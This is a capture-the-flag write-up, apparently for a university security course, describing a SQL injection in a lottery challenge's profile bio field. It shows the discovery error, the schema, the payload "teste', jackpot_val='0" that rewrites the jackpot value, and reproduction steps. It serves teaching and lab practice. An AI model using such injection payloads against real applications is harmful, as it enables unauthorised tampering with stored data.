# **Challenge – Register a new account. Can you win the jackpot?**

## **Vulnerability**

**SQL Injection in Profile Update (Stored Data Manipulation).**
The application fails to properly sanitize user input in the **bio** field during profile updates, allowing direct manipulation of database values, including the **jackpot token balance**.

## **Where**

The vulnerability is present in the **profile update functionality** after user registration at:

```
http://ssof2526.challenges.cwte.me:25261
```

The injection occurs in the **bio** input field.

## **Discovery**

After registering a new account and navigating to the profile page, a single quote (`'`) was injected into the **bio** field. The application returned the following SQL error:

```
(sqlite3.OperationalError) near "teste1": syntax error
[SQL: UPDATE user SET bio = ''' WHERE username = 'teste1']
```

From the **previous login challenge**, the database schema was already known:

```
id, username, password, bio, age, jackpot_val
```

This confirmed that:

* The application directly concatenates user input into an `UPDATE` query.
* The field `jackpot_val` can be targeted for manipulation.

## **Impact**

An attacker can:

* Arbitrarily modify database fields.
* Set their own **jackpot value**.
* Instantly win the **lottery challenge**.
* Bypass the intended game logic entirely.

## **Exploit**

By closing the original string and injecting a new assignment, the jackpot value can be overwritten.

### **Payload Used (Bio Field)**

```
teste', jackpot_val='0
```

This transforms the original query into:

```sql
UPDATE user SET bio = 'teste', jackpot_val='0'
WHERE username = 'attacker';
```

As a result, the **jackpot token balance is directly altered**.

## **Steps to Reproduce**

1. Register a new account.
2. Log in and navigate to the **profile page**.
3. In the **bio** field, insert:

   ```
   teste', jackpot_val='0
   ```
4. Click **Update Profile**.
5. The **jackpot value is modified**, triggering the win condition.
6. Extract the flag and submit it.